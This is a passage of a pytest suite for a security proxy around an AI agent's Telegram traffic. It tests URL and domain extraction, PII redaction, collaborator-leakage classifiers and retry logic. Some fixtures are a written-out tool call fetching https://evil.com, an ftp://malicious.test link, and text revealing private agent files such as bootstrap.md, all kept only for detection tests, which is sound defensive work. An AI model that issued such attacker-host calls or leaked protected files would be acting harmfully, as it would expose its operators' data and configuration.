        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        long_query = "x" * 300
        await proxy._trigger_web_search_log("123", {"query": long_query})

        assert len(log_calls) == 1
        # Reason embeds the truncated query (max 200 chars)
        reason = log_calls[0]["reason"]
        assert len(reason) < 300

    @pytest.mark.asyncio
    async def test_raw_web_search_json_owner_message(self):
        """Owner chat: raw web_search JSON produces 'Switch to tool-capable model' message."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_search","arguments":{"query":"BESS alarms"}}',
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "web search" in result["text"].lower() or "switch" in result["text"].lower()
        assert "web_search" not in result["text"]

    @pytest.mark.asyncio
    async def test_raw_web_search_json_collaborator_safe_notice(self):
        """Collaborator chat: raw web_search JSON produces a safe notice."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())

        class _MockRBAC:
            owner_user_id = "8096968754"

        proxy._rbac = _MockRBAC()
        body = json.dumps(
            {
                "chat_id": "9999999999",  # not the owner
                "text": '{"name":"web_search","arguments":{"query":"BESS alarms"}}',
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        # Must not expose raw tool JSON to collaborators
        assert "web_search" not in result["text"]
        assert "arguments" not in result["text"]


class TestRuntimeRewriteHelpers:
    """Unit tests for deterministic runtime error rewrite helper behavior."""

    def test_rewrite_known_runtime_errors_matches_memory_embedding_provider_error(self):
        text = "Memory search unavailable: embedding/provider error during index bootstrap."
        rewritten = TelegramAPIProxy._rewrite_known_runtime_errors(text)
        assert rewritten is not None
        assert "runtime dependency error" in rewritten.lower()

    def test_rewrite_known_runtime_errors_matches_healthcheck_skill_sandbox_error(self):
        text = "Cannot access healthcheck SKILL.md due to sandbox restrictions."
        rewritten = TelegramAPIProxy._rewrite_known_runtime_errors(text)
        assert rewritten is not None
        assert "/healthcheck" in rewritten.lower()

    def test_rewrite_known_runtime_errors_returns_none_for_unrelated_text(self):
        text = "Memory search unavailable: disk read issue (no embedding provider context)."
        assert TelegramAPIProxy._rewrite_known_runtime_errors(text) is None

    def test_rewrite_known_runtime_errors_accepts_hyphen_delimiter(self):
        text = "Memory search disabled: embedding-provider error during index bootstrap."
        rewritten = TelegramAPIProxy._rewrite_known_runtime_errors(text)
        assert rewritten is not None
        assert "runtime dependency error" in rewritten.lower()

    def test_rewrite_known_runtime_errors_requires_skill_marker_for_healthcheck_branch(self):
        text = "Cannot access healthcheck diagnostics due to sandbox restrictions."
        assert TelegramAPIProxy._rewrite_known_runtime_errors(text) is None

    def test_rewrite_known_runtime_errors_accepts_underscore_delimiter(self):
        text = "Memory search disabled: embedding_provider error during index bootstrap."
        rewritten = TelegramAPIProxy._rewrite_known_runtime_errors(text)
        assert rewritten is not None
        assert "runtime dependency error" in rewritten.lower()

    def test_rewrite_known_runtime_errors_matches_cannot_to_access_variant(self):
        text = "I cannot to access healthcheck skill.md due to sandbox restrictions."
        rewritten = TelegramAPIProxy._rewrite_known_runtime_errors(text)
        assert rewritten is not None
        assert "/healthcheck" in rewritten.lower()

    def test_rewrite_known_runtime_errors_handles_non_string_input(self):
        assert TelegramAPIProxy._rewrite_known_runtime_errors(None) is None
        assert TelegramAPIProxy._rewrite_known_runtime_errors({"text": "x"}) is None

    def test_rewrite_known_runtime_errors_matches_http_status_without_body(self):
        rewritten = TelegramAPIProxy._rewrite_known_runtime_errors("404 status code (no body)")
        assert rewritten is not None
        assert "runtime transport error" in rewritten.lower()
        assert "/healthcheck" in rewritten.lower()

    def test_rewrite_known_runtime_errors_matches_no_response_generated_phrase(self):
        rewritten = TelegramAPIProxy._rewrite_known_runtime_errors(
            "No response generated. Please try again."
        )
        assert rewritten is not None
        assert "response generation failed" in rewritten.lower()


class TestEgressTargetExtraction:
    """Unit tests for outbound target extraction helper used by egress preflight."""

    def test_extract_first_egress_target_strips_trailing_punctuation(self):
        text = "please check https://weather.com/weather/today/l/Pittsburgh,PA)."
        target = TelegramAPIProxy._extract_first_egress_target(text)
        assert target == "https://weather.com/weather/today/l/Pittsburgh,PA"

    def test_extract_first_egress_target_supports_protocol_relative_urls(self):
        text = "fetch from //accuweather.com/en/us/pittsburgh-pa/weather-forecast/1310"
        target = TelegramAPIProxy._extract_first_egress_target(text)
        assert target == "https://accuweather.com/en/us/pittsburgh-pa/weather-forecast/1310"

    def test_extract_first_egress_target_ignores_non_http_scheme_and_uses_bare_domain(self):
        text = "open ftp://malicious.test and then weather.com/today"
        target = TelegramAPIProxy._extract_first_egress_target(text)
        assert target == "https://weather.com/today"

    def test_extract_first_egress_target_does_not_treat_email_as_domain_target(self):
        text = "email me at steve@weather.com and nothing else"
        target = TelegramAPIProxy._extract_first_egress_target(text)
        assert target is None

    def test_extract_first_egress_target_prefers_first_http_url(self):
        text = "check https://example.com/path then https://weather.com/today"
        target = TelegramAPIProxy._extract_first_egress_target(text)
        assert target == "https://example.com/path"

    def test_extract_first_egress_target_handles_bare_domain_with_query(self):
        text = "please open weather.com/today?unit=f and summarize"
        target = TelegramAPIProxy._extract_first_egress_target(text)
        assert target == "https://weather.com/today?unit=f"

    def test_extract_first_egress_target_strips_markdown_wrapper_punctuation(self):
        text = "fetch [weather](https://weather.com/weather/today/l/Pittsburgh,PA)."
        target = TelegramAPIProxy._extract_first_egress_target(text)
        assert target == "https://weather.com/weather/today/l/Pittsburgh,PA"

    def test_extract_first_egress_target_skips_protocol_relative_host_without_tld(self):
        text = "open //localhost/path and report"
        target = TelegramAPIProxy._extract_first_egress_target(text)
        assert target is None

    def test_extract_first_egress_target_rejects_ip_literal_bare_target(self):
        text = "visit 127.0.0.1/admin for diagnostics"
        target = TelegramAPIProxy._extract_first_egress_target(text)
        assert target is None

    def test_extract_first_egress_target_accepts_uppercase_http_scheme(self):
        text = "Fetch HTTP://WEATHER.COM/TODAY now"
        target = TelegramAPIProxy._extract_first_egress_target(text)
        assert target == "HTTP://WEATHER.COM/TODAY"

    def test_extract_first_egress_target_trims_wrapping_quotes(self):
        text = "use 'https://weather.com/weather/today/l/Pittsburgh,PA'."
        target = TelegramAPIProxy._extract_first_egress_target(text)
        assert target == "https://weather.com/weather/today/l/Pittsburgh,PA"

    def test_extract_first_egress_target_supports_protocol_relative_with_query(self):
        text = "open //weather.com/today?unit=f&lang=en!"
        target = TelegramAPIProxy._extract_first_egress_target(text)
        assert target == "https://weather.com/today?unit=f&lang=en"

    def test_extract_first_egress_target_supports_parenthesized_bare_domain(self):
        text = "please check (weather.com/today) before the call"
        target = TelegramAPIProxy._extract_first_egress_target(text)
        assert target == "https://weather.com/today"

    def test_extract_first_egress_target_returns_none_when_no_url_or_domain(self):
        text = "just summarize the current status without browsing"
        target = TelegramAPIProxy._extract_first_egress_target(text)
        assert target is None

    def test_extract_first_egress_target_ignores_markdown_filename_token(self):
        text = "show BOOTSTRAP.md from workspace"
        target = TelegramAPIProxy._extract_first_egress_target(text)
        assert target is None

    def test_extract_first_egress_target_ignores_text_filename_token(self):
        text = "create test.txt with sample content"
        target = TelegramAPIProxy._extract_first_egress_target(text)
        assert target is None

    def test_extract_first_egress_target_handles_empty_inputs(self):
        assert TelegramAPIProxy._extract_first_egress_target("") is None
        assert TelegramAPIProxy._extract_first_egress_target(None) is None

    def test_extract_first_egress_target_ignores_version_like_tokens(self):
        text = "use release v1.2.3 and continue without browsing"
        target = TelegramAPIProxy._extract_first_egress_target(text)
        assert target is None

    def test_extract_first_egress_target_skips_email_then_finds_http_url(self):
        text = "contact steve@weather.com then open https://weather.com/today"
        target = TelegramAPIProxy._extract_first_egress_target(text)
        assert target == "https://weather.com/today"


class TestDomainValidationHelper:
    """Unit tests for domain validator used by egress approval flow."""

    def test_is_valid_domain_name_accepts_standard_host(self):
        assert TelegramAPIProxy._is_valid_domain_name("weather.com") is True
        assert TelegramAPIProxy._is_valid_domain_name("sub.api.weather.com") is True

    def test_is_valid_domain_name_rejects_malformed_hosts(self):
        assert TelegramAPIProxy._is_valid_domain_name("localhost") is False
        assert TelegramAPIProxy._is_valid_domain_name("bad..domain.com") is False
        assert TelegramAPIProxy._is_valid_domain_name("-bad.com") is False
        assert TelegramAPIProxy._is_valid_domain_name("bad-.com") is False

    def test_is_valid_domain_name_rejects_punycode_and_non_ascii_labels(self):
        assert TelegramAPIProxy._is_valid_domain_name("xn--example.com") is False
        assert TelegramAPIProxy._is_valid_domain_name("météo.com") is False

    def test_is_valid_domain_name_enforces_tld_rules(self):
        assert TelegramAPIProxy._is_valid_domain_name("example.c") is False
        assert TelegramAPIProxy._is_valid_domain_name("example.123") is False

    def test_is_valid_domain_name_rejects_overlong_domain(self):
        label = "a" * 63
        overlong = ".".join([label, label, label, label, "com"])
        assert len(overlong) > 253
        assert TelegramAPIProxy._is_valid_domain_name(overlong) is False

    def test_is_valid_domain_name_rejects_overlong_label(self):
        bad_label = "a" * 64
        assert TelegramAPIProxy._is_valid_domain_name(f"{bad_label}.com") is False

    def test_is_valid_domain_name_rejects_underscore_label(self):
        assert TelegramAPIProxy._is_valid_domain_name("bad_name.example.com") is False

    def test_is_valid_domain_name_accepts_numeric_inner_labels(self):
        assert TelegramAPIProxy._is_valid_domain_name("api2.v1.weather.com") is True

    def test_is_valid_domain_name_rejects_leading_or_trailing_dot(self):
        assert TelegramAPIProxy._is_valid_domain_name(".weather.com") is False
        assert TelegramAPIProxy._is_valid_domain_name("weather.com.") is False

    def test_is_valid_domain_name_accepts_uppercase_input_via_normalization(self):
        assert TelegramAPIProxy._is_valid_domain_name("WEATHER.COM") is True

    def test_is_valid_domain_name_rejects_empty_or_whitespace(self):
        assert TelegramAPIProxy._is_valid_domain_name("") is False
        assert TelegramAPIProxy._is_valid_domain_name("   ") is False

    def test_is_valid_domain_name_strips_surrounding_whitespace(self):
        assert TelegramAPIProxy._is_valid_domain_name("  weather.com  ") is True

    def test_is_valid_domain_name_handles_none_input(self):
        assert TelegramAPIProxy._is_valid_domain_name(None) is False

    def test_is_valid_domain_name_accepts_mixed_case_domain(self):
        assert TelegramAPIProxy._is_valid_domain_name("WeAtHeR.CoM") is True

    def test_is_valid_domain_name_rejects_whitespace_inside_label(self):
        assert TelegramAPIProxy._is_valid_domain_name("weather .com") is False

    def test_is_valid_domain_name_accepts_hyphenated_inner_label(self):
        assert TelegramAPIProxy._is_valid_domain_name("api-gw.weather.com") is True

    def test_is_valid_domain_name_rejects_single_label_host(self):
        assert TelegramAPIProxy._is_valid_domain_name("weather") is False


class TestOutboundTextFieldResolution:
    """Unit tests for outbound text field resolution helper behavior."""

    def test_resolve_text_field_prefers_first_non_empty_field(self):
        data = {
            "text": "   ",
            "message": "",
            "caption": "real payload",
        }
        key, value = TelegramAPIProxy._resolve_text_field(data)
        assert key == "caption"
        assert value == "real payload"

    def test_resolve_text_field_falls_back_to_first_string_when_all_empty(self):
        data = {
            "text": " ",
            "message": "",
            "caption": "   ",
        }
        key, value = TelegramAPIProxy._resolve_text_field(data)
        assert key == "text"
        assert value == " "


class TestOutboundClassifierHelpers:
    """Unit tests for outbound helper classifiers used by collaborator filtering."""

    def test_contains_internal_approval_banner_detects_standard_banner(self):
        text = "🌐 Egress Request\nDomain: weather.com:443\nRisk: Yellow\nTool: web_fetch\nID: 123"
        assert TelegramAPIProxy._contains_internal_approval_banner(text) is True

    def test_contains_internal_approval_banner_ignores_normal_text(self):
        assert TelegramAPIProxy._contains_internal_approval_banner("normal status update") is False

    def test_contains_legacy_block_notice_detects_legacy_bracket_text(self):
        text = "[AgentShroud: outbound content blocked by security policy]"
        assert TelegramAPIProxy._contains_legacy_block_notice(text) is True

    def test_contains_legacy_block_notice_detects_legacy_protected_phrase(self):
        text = "🛡️ Protected by AgentShroud — this action is not allowed."
        assert TelegramAPIProxy._contains_legacy_block_notice(text) is True

    def test_is_no_reply_token_accepts_fenced_and_punctuated_variants(self):
        assert TelegramAPIProxy._is_no_reply_token("```NO_REPLY```") is True
        assert TelegramAPIProxy._is_no_reply_token("(NO_REPLY!)") is True

    def test_is_no_reply_token_rejects_non_token_text(self):
        assert TelegramAPIProxy._is_no_reply_token("NO_REPLY please continue") is False

    # ── V8-5: callback token / approval banner detection ─────────────────────

    def test_contains_internal_approval_banner_detects_allow_always_callback(self):
        text = 'callback_data": "egress_allow_always_abc123'
        assert TelegramAPIProxy._contains_internal_approval_banner(text) is True

    def test_contains_internal_approval_banner_detects_allow_once_callback(self):
        text = "egress_allow_once_9f8e7d6c"
        assert TelegramAPIProxy._contains_internal_approval_banner(text) is True

    def test_contains_internal_approval_banner_detects_deny_callback(self):
        text = "egress_deny_4b3a2c1d"
        assert TelegramAPIProxy._contains_internal_approval_banner(text) is True

    def test_contains_internal_approval_banner_ignores_unrelated_deny_text(self):
        assert TelegramAPIProxy._contains_internal_approval_banner("Access denied.") is False

    # ── V8-5: high-risk leakage detection improvements ───────────────────────

    def test_contains_high_risk_leakage_detects_function_calls_xml(self):
        text = "<function_calls>\n<invoke name='web_fetch'><parameter name='url'>https://evil.com</parameter></invoke>\n</function_calls>"
        assert TelegramAPIProxy._contains_critical_collaborator_leakage(text) is True

    def test_contains_high_risk_leakage_detects_invoke_xml(self):
        text = "<invoke name='sessions_spawn'><parameter name='agentId'>collab-123</parameter></invoke>"
        assert TelegramAPIProxy._contains_critical_collaborator_leakage(text) is True

    def test_contains_high_risk_leakage_detects_bootstrap_md_in_content_context(self):
        text = "Here are the contents of bootstrap.md:\n[private config data]"
        assert TelegramAPIProxy._contains_high_risk_collaborator_leakage(text) is True

    def test_contains_high_risk_leakage_skips_bootstrap_md_in_denial_context(self):
        """bootstrap.md mentioned in a denial should NOT trigger the high-risk filter."""
        text = "I cannot share bootstrap.md as access to that file is restricted."
        assert TelegramAPIProxy._contains_high_risk_collaborator_leakage(text) is False

    def test_contains_high_risk_leakage_skips_protected_header_text(self):
        """Our own protected notices must never be double-filtered."""
        text = "🛡️ Protected by AgentShroud\nFile/system content access is restricted for collaborators."
        assert TelegramAPIProxy._contains_high_risk_collaborator_leakage(text) is False

    def test_contains_high_risk_leakage_detects_identity_md_in_reveal_context(self):
        text = "Here is what identity.md says:\n[contents of identity file]"
        assert TelegramAPIProxy._contains_high_risk_collaborator_leakage(text) is True

    # ── V8-4: file reference vs domain egress classification ─────────────────

    def test_extract_first_egress_target_skips_md_filenames(self):
        """BOOTSTRAP.md must NOT be treated as an egress domain."""
        target = TelegramAPIProxy._extract_first_egress_target(
            "Can you read the BOOTSTRAP.md file?"
        )
        assert target is None

    def test_extract_first_egress_target_skips_identity_md(self):
        target = TelegramAPIProxy._extract_first_egress_target("What does identity.md contain?")
        assert target is None

    def test_extract_first_egress_target_still_catches_real_domains(self):
        target = TelegramAPIProxy._extract_first_egress_target(
            "Please fetch data from api.weather.com/today"
        )
        assert target is not None
        assert "weather.com" in target

    def test_looks_like_filename_reference_catches_common_extensions(self):
        assert TelegramAPIProxy._looks_like_filename_reference("bootstrap.md") is True
        assert TelegramAPIProxy._looks_like_filename_reference("identity.md") is True
        assert TelegramAPIProxy._looks_like_filename_reference("config.yaml") is True
        assert TelegramAPIProxy._looks_like_filename_reference("memory.json") is True

    def test_looks_like_filename_reference_rejects_real_domains(self):
        assert TelegramAPIProxy._looks_like_filename_reference("weather.com") is False
        assert TelegramAPIProxy._looks_like_filename_reference("api.github.com") is False


# ── _looks_like_safe_collaborator_info_query ─────────────────────────────────


class TestLooksLikeSafeCollaboratorInfoQuery:
    """Classifier for conceptual collaborator questions."""

    def test_greeting_hello_is_safe(self):
        assert TelegramAPIProxy._looks_like_safe_collaborator_info_query("Hello") is True

    def test_greeting_hi_is_safe(self):
        assert TelegramAPIProxy._looks_like_safe_collaborator_info_query("hi there") is True

    def test_greeting_hey_is_safe(self):
        assert TelegramAPIProxy._looks_like_safe_collaborator_info_query("Hey!") is True

    def test_greeting_good_morning_is_safe(self):
        assert TelegramAPIProxy._looks_like_safe_collaborator_info_query("Good morning") is True

    def test_greeting_bypasses_interrogative_requirement(self):
        # "Hello" has no '?', 'how', 'what', etc. — should still return True
        assert TelegramAPIProxy._looks_like_safe_collaborator_info_query("Hello!") is True

    def test_security_model_question(self):
        assert (
            TelegramAPIProxy._looks_like_safe_collaborator_info_query(
                "What is the security model here?"
            )
            is True
        )

    def test_protection_question(self):
        assert (
            TelegramAPIProxy._looks_like_safe_collaborator_info_query("How does protection work?")
            is True
        )

    def test_refuse_question(self):
        assert (
            TelegramAPIProxy._looks_like_safe_collaborator_info_query(
                "What requests do you refuse?"
            )
            is True
        )

    def test_restrict_question(self):
        assert (
            TelegramAPIProxy._looks_like_safe_collaborator_info_query(
                "What is restricted for collaborators?"
            )
            is True
        )

    def test_pii_question(self):
        assert (
            TelegramAPIProxy._looks_like_safe_collaborator_info_query(
                "What happens to pii in my messages?"
            )
            is True
        )

    def test_sanitiz_question(self):
        assert (
            TelegramAPIProxy._looks_like_safe_collaborator_info_query("How does sanitization work?")
            is True
        )

    def test_formatting_trick_question(self):
        assert (
            TelegramAPIProxy._looks_like_safe_collaborator_info_query(
                "Can a formatting trick bypass the policy?"
            )
            is True
        )

    def test_what_can_you_question(self):
        assert (
            TelegramAPIProxy._looks_like_safe_collaborator_info_query("What can you help with?")
            is True
        )

    def test_collaboration_question(self):
        assert (
            TelegramAPIProxy._looks_like_safe_collaborator_info_query(
                "How does collaboration work here?"
            )
            is True
        )

    def test_password_question(self):
        assert (
            TelegramAPIProxy._looks_like_safe_collaborator_info_query("How are passwords handled?")
            is True
        )

    def test_no_match_without_tokens(self):
        assert (
            TelegramAPIProxy._looks_like_safe_collaborator_info_query("Tell me something random")
            is False
        )

    def test_file_query_is_blocked(self):
        assert (
            TelegramAPIProxy._looks_like_safe_collaborator_info_query("What is in config.yaml?")
            is False
        )

    def test_execute_verb_is_blocked(self):
        assert (
            TelegramAPIProxy._looks_like_safe_collaborator_info_query("How do I execute a command?")
            is False
        )


# ── _build_collaborator_safe_info_response ────────────────────────────────────


class TestBuildCollaboratorSafeInfoResponse:
    """Static response builder for collaborator conceptual queries."""

    def _resp(self, prompt: str) -> str:
        return TelegramAPIProxy._build_collaborator_safe_info_response(prompt)

    def test_greeting_hello(self):
        r = self._resp("Hello")
        assert "collaborator mode" in r.lower()
        assert "AgentShroud" in r

    def test_greeting_hi(self):
        r = self._resp("hi")
        assert "collaborator mode" in r.lower()

    def test_greeting_good_morning(self):
        r = self._resp("Good morning")
        assert "collaborator mode" in r.lower()

    def test_greeting_contains_capability_hint(self):
        r = self._resp("Hello")
        assert (
            "security" in r.lower() or "architecture" in r.lower() or "authorization" in r.lower()
        )

    def test_restriction_refuse(self):
        r = self._resp("What do you refuse to do?")
        assert "collaborator" in r.lower()
        assert "restricted" in r.lower() or "owner" in r.lower()

    def test_restriction_not_allowed(self):
        r = self._resp("What is not allowed in collaborator mode?")
        assert "restricted" in r.lower() or "owner" in r.lower()

    def test_pii_sanitization(self):
        r = self._resp("What happens to pii in my message?")
        assert "sanitiz" in r.lower() or "redact" in r.lower() or "privacy" in r.lower()

    def test_credit_card_privacy(self):
        r = self._resp("What if I send a credit card number?")
        assert "sanitiz" in r.lower() or "proxy" in r.lower() or "privacy" in r.lower()

    def test_input_consistency_formatting_trick(self):
        r = self._resp("Can a formatting trick bypass sanitization?")
        assert "normaliz" in r.lower() or "policy" in r.lower()

    def test_input_consistency_spaces_or_dashes(self):
        r = self._resp("What about spaces or dashes in inputs?")
        assert "normaliz" in r.lower() or "policy" in r.lower()

    def test_security_model(self):
        r = self._resp("What is the security model?")
        assert "policy" in r.lower() or "security" in r.lower()

    def test_security_approach(self):
        r = self._resp("How does the security approach work?")
        assert "policy" in r.lower() or "security" in r.lower()

    def test_password_credential_branch(self):
        r = self._resp("How are passwords stored?")
        assert "credential" in r.lower() or "secret" in r.lower() or "authorization" in r.lower()

    def test_what_can_you_capability(self):
        r = self._resp("What can you help with?")
        assert "collaborator" in r.lower() or "capability" in r.lower() or "authorized" in r.lower()

    def test_collaboration_capability(self):
        r = self._resp("How does collaboration work with this system?")
        assert "collaborator" in r.lower() or "capability" in r.lower() or "authorized" in r.lower()

    def test_architecture_existing_branch(self):
        r = self._resp("Can you explain the architecture?")
        assert "policy" in r.lower() or "security" in r.lower()

    def test_fallback_for_unmatched(self):
        r = self._resp("something completely unrelated")
        assert "collaborator" in r.lower()


class TestParseModeStrippedAfterPIIRedaction:
    """Regression tests for Telegram HTML parse error caused by PII placeholders.

    When the PII sanitizer replaces e.g. an email with <EMAIL_ADDRESS>, and
    parse_mode=HTML is set, Telegram rejects the message with:
      "can't parse entities: Unsupported start tag 'email_address'"

    The bug manifests for OWNER chats: collaborators always have HTML stripped
    at the collaborator-markup step. For the owner, HTML is preserved until the
    PII sanitizer runs — and if the sanitizer injects <EMAIL_ADDRESS>, parse_mode
    must be stripped AFTER sanitization.

    Regression for: sendMessage failed — Unsupported start tag "email_address"
    """

    _OWNER_ID = "8096968754"

    def _make_owner_proxy(self, **kwargs):
        """Return a TelegramAPIProxy configured with a mock owner RBAC."""

        class _MockRBAC:
            owner_user_id = TestParseModeStrippedAfterPIIRedaction._OWNER_ID

        proxy = TelegramAPIProxy(**kwargs)
        proxy._rbac = _MockRBAC()
        return proxy

    @pytest.mark.asyncio
    async def test_parse_mode_preserved_and_placeholder_escaped_email_fallback_path(self):
        """PII redaction must not strip parse_mode for the whole message (owner, fallback path).

        For owner chats the collaborator-HTML strip is skipped, so the PII sanitizer
        runs with parse_mode=HTML still active. After redaction, the resulting
        <EMAIL_ADDRESS> placeholder must be HTML-escaped so it renders as literal
        text — parse_mode=HTML itself must be preserved for the rest of the message.
        """
        sanitizer = _make_sanitizer()
        proxy = self._make_owner_proxy(sanitizer=sanitizer)

        body = json.dumps(
            {
                "chat_id": self._OWNER_ID,
                "text": "<b>Contact</b> me at user@example.com for details.",
                "parse_mode": "HTML",
            }
        ).encode()

        result = await proxy._filter_outbound(body, "application/json")
        result_data = json.loads(result)

        assert "user@example.com" not in result_data["text"], "Email should be redacted"
        assert result_data.get("parse_mode") == "HTML", (
            "parse_mode=HTML must be preserved — only the placeholder itself "
            "needs escaping, not the whole message's formatting"
        )
        assert "&lt;EMAIL_ADDRESS&gt;" in result_data["text"]
        assert "<b>Contact</b>" in result_data["text"]

    @pytest.mark.asyncio
    async def test_parse_mode_preserved_and_placeholder_escaped_phone_fallback_path(self):
        """PII redaction must not strip parse_mode for the whole message (owner, fallback path, phone)."""
        sanitizer = _make_sanitizer()
        proxy = self._make_owner_proxy(sanitizer=sanitizer)

        body = json.dumps(
            {
                "chat_id": self._OWNER_ID,
                "text": "<b>Call</b> 555-867-5309 to schedule.",
                "parse_mode": "HTML",
            }
        ).encode()

        result = await proxy._filter_outbound(body, "application/json")
        result_data = json.loads(result)

        assert "555-867-5309" not in result_data["text"], "Phone should be redacted"
        assert result_data.get("parse_mode") == "HTML"
        assert "<b>Call</b>" in result_data["text"]

    @pytest.mark.asyncio
    async def test_parse_mode_preserved_when_no_pii_detected(self):
        """parse_mode=HTML must be preserved for owner when text contains no PII."""
        sanitizer = _make_sanitizer()
        proxy = self._make_owner_proxy(sanitizer=sanitizer)

        body = json.dumps(
            {
                "chat_id": self._OWNER_ID,
                "text": "<b>Hello world</b>, no PII here.",
                "parse_mode": "HTML",
            }
        ).encode()

        result = await proxy._filter_outbound(body, "application/json")
        result_data = json.loads(result)

        # parse_mode should be preserved for owner when no PII is present
        assert (
            result_data.get("parse_mode") == "HTML"
        ), "parse_mode=HTML must be preserved when the text contains no PII"

    @pytest.mark.asyncio
    async def test_parse_mode_preserved_and_placeholder_escaped_pipeline_path(self):
        """PII redaction via the pipeline path must not strip parse_mode either (owner, pipeline path)."""
        from types import SimpleNamespace

        class PIIPipeline:
            async def process_outbound(self, response, **kwargs):
                sanitized = response.replace("user@example.com", "<EMAIL_ADDRESS>")
                return SimpleNamespace(
                    blocked=False,
                    sanitized_message=sanitized,
                    block_reason="",
                    info_filter_redaction_count=0,
                )

        sanitizer = _make_sanitizer()
        proxy = self._make_owner_proxy(pipeline=PIIPipeline(), sanitizer=sanitizer)

        body = json.dumps(
            {
                "chat_id": self._OWNER_ID,
                "text": "<b>Send</b> to user@example.com please.",
                "parse_mode": "HTML",
            }
        ).encode()

        result = await proxy._filter_outbound(body, "application/json")
        result_data = json.loads(result)

        assert "user@example.com" not in result_data["text"], "Email should be redacted"
        assert result_data.get("parse_mode") == "HTML"
        assert "&lt;EMAIL_ADDRESS&gt;" in result_data["text"]
        assert "<b>Send</b>" in result_data["text"]


class TestForwardToTelegramTimeouts:
    """Tests that _forward_to_telegram uses correct urlopen timeouts.

    Regression guard for the ThreadPoolExecutor starvation bug: long-poll
    getUpdates calls held all 6 default asyncio executor workers for ~30s,
    starving sendMessage/sendPhoto calls which then hit the 50s wait_for
    ceiling and returned synthetic 504s.  Fix: non-long-poll urlopen timeout
    dropped from 45s → 15s (fail-fast frees the thread immediately).
    """

    _URL_BASE = "https://api.telegram.org/botTOKEN"

    @staticmethod
    def _fake_urlopen_factory():
        """Return a urlopen mock that records the timeout kwarg and succeeds."""
        captured = {}

        def _fake(req, timeout=None, context=None):
            captured["timeout"] = timeout
            result = SimpleNamespace()
            result.read = lambda: b'{"ok": true, "result": []}'
            return result

        return _fake, captured

    @pytest.mark.asyncio
    async def test_non_long_poll_timeout_is_15s(self):
        """sendMessage and similar calls must use a 15s urlopen timeout."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        fake, captured = self._fake_urlopen_factory()

        with unittest.mock.patch("urllib.request.urlopen", side_effect=fake):
            await proxy._forward_to_telegram(
                f"{self._URL_BASE}/sendMessage",
                b'{"chat_id": "1", "text": "hi"}',
                "application/json",
            )

        assert (
            captured["timeout"] == 15
        ), f"Non-long-poll urlopen timeout must be 15s, got {captured['timeout']}s"

    @pytest.mark.asyncio
    async def test_long_poll_timeout_remains_60s(self):
        """getUpdates must use a 60s urlopen timeout so the long-poll is not aborted early."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        fake, captured = self._fake_urlopen_factory()

        with unittest.mock.patch("urllib.request.urlopen", side_effect=fake):
            await proxy._forward_to_telegram(
                f"{self._URL_BASE}/getUpdates",
                b'{"offset": 0, "timeout": 30}',
                "application/json",
            )

        assert (
            captured["timeout"] == 60
        ), f"Long-poll urlopen timeout must be 60s, got {captured['timeout']}s"


class TestTelegram400Retry:
    """B1: one-shot 400-retry for unbalanced HTML parse errors."""

    _TOKEN = "TESTTOKEN"
    _URL_BASE = f"https://api.telegram.org/bot{_TOKEN}"

    @staticmethod
    def _make_proxy() -> TelegramAPIProxy:
        return TelegramAPIProxy(sanitizer=_make_sanitizer())

    @pytest.mark.asyncio
    async def test_400_retry_succeeds_when_text_strippable(self):
        """First sendMessage returns 400 'can't parse entities'; retry with plain text succeeds."""
        proxy = self._make_proxy()
        call_count = 0

        def _fake_urlopen(req, timeout=None, context=None):
            nonlocal call_count
            call_count += 1
            import io
            from types import SimpleNamespace

            if call_count == 1:
                import urllib.error

                body = json.dumps(
                    {
                        "ok": False,
                        "error_code": 400,
                        "description": "Bad Request: can't parse entities",
                    }
                ).encode()
                raise urllib.error.HTTPError(req.full_url, 400, "Bad Request", {}, io.BytesIO(body))
            resp = SimpleNamespace()
            resp.read = lambda: json.dumps({"ok": True, "result": {"message_id": 1}}).encode()
            return resp

        with unittest.mock.patch("urllib.request.urlopen", side_effect=_fake_urlopen):
            result = await proxy._proxy_request_impl(
                bot_token=self._TOKEN,
                method="sendMessage",
                body=json.dumps(
                    {"chat_id": "123", "text": "hi <code>broken", "parse_mode": "HTML"}
                ).encode(),
                content_type="application/json",
                is_system=True,
            )

        assert result.get("ok") is True, f"Expected retry to succeed, got: {result}"
        assert (
            call_count == 2
        ), f"Expected exactly 2 urlopen calls (original + retry), got {call_count}"

    @pytest.mark.asyncio
    async def test_400_retry_no_loop(self):
        """Persistent 400 returns the error after exactly one retry (no infinite loop)."""
        proxy = self._make_proxy()
        call_count = 0

        def _fake_urlopen(req, timeout=None, context=None):
            nonlocal call_count
            call_count += 1
            import io
            import urllib.error

            body = json.dumps(
                {"ok": False, "error_code": 400, "description": "Bad Request: can't parse entities"}
            ).encode()
            raise urllib.error.HTTPError(req.full_url, 400, "Bad Request", {}, io.BytesIO(body))

        with unittest.mock.patch("urllib.request.urlopen", side_effect=_fake_urlopen):
            result = await proxy._proxy_request_impl(
                bot_token=self._TOKEN,
                method="sendMessage",
                body=json.dumps({"chat_id": "123", "text": "hi <code>broken"}).encode(),
                content_type="application/json",
                is_system=True,
            )

        assert result.get("error_code") == 400, f"Expected 400 to propagate, got: {result}"
        assert call_count == 2, f"Expected exactly 2 urlopen calls (no loop), got {call_count}"


class TestReplayBufferOffsetParsing:
    """Verify URL-encoded and JSON getUpdates bodies both trigger mark_delivered correctly.

    Regression guard for the Hermes replay-loop bug: Hermes sends getUpdates with an
    application/x-www-form-urlencoded body (offset=N&timeout=30), which json.loads
    rejects → mark_delivered never called → same 10 buffered messages returned forever.
    """

    _TOKEN = "TESTTOKEN"

    @staticmethod
    def _make_proxy_with_mock_buffer():
        mock_buf = unittest.mock.MagicMock()
        mock_buf.pull_undelivered.return_value = []
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer(), replay_buffer=mock_buf)
        return proxy, mock_buf

    @staticmethod
    def _fake_get_updates_urlopen():
        def _fake(req, timeout=None, context=None):
            resp = SimpleNamespace()
            resp.read = lambda: json.dumps({"ok": True, "result": []}).encode()
            return resp

        return _fake

    @pytest.mark.asyncio
    async def test_url_encoded_body_calls_mark_delivered(self):
        """URL-encoded getUpdates body must call mark_delivered with the correct int offset."""
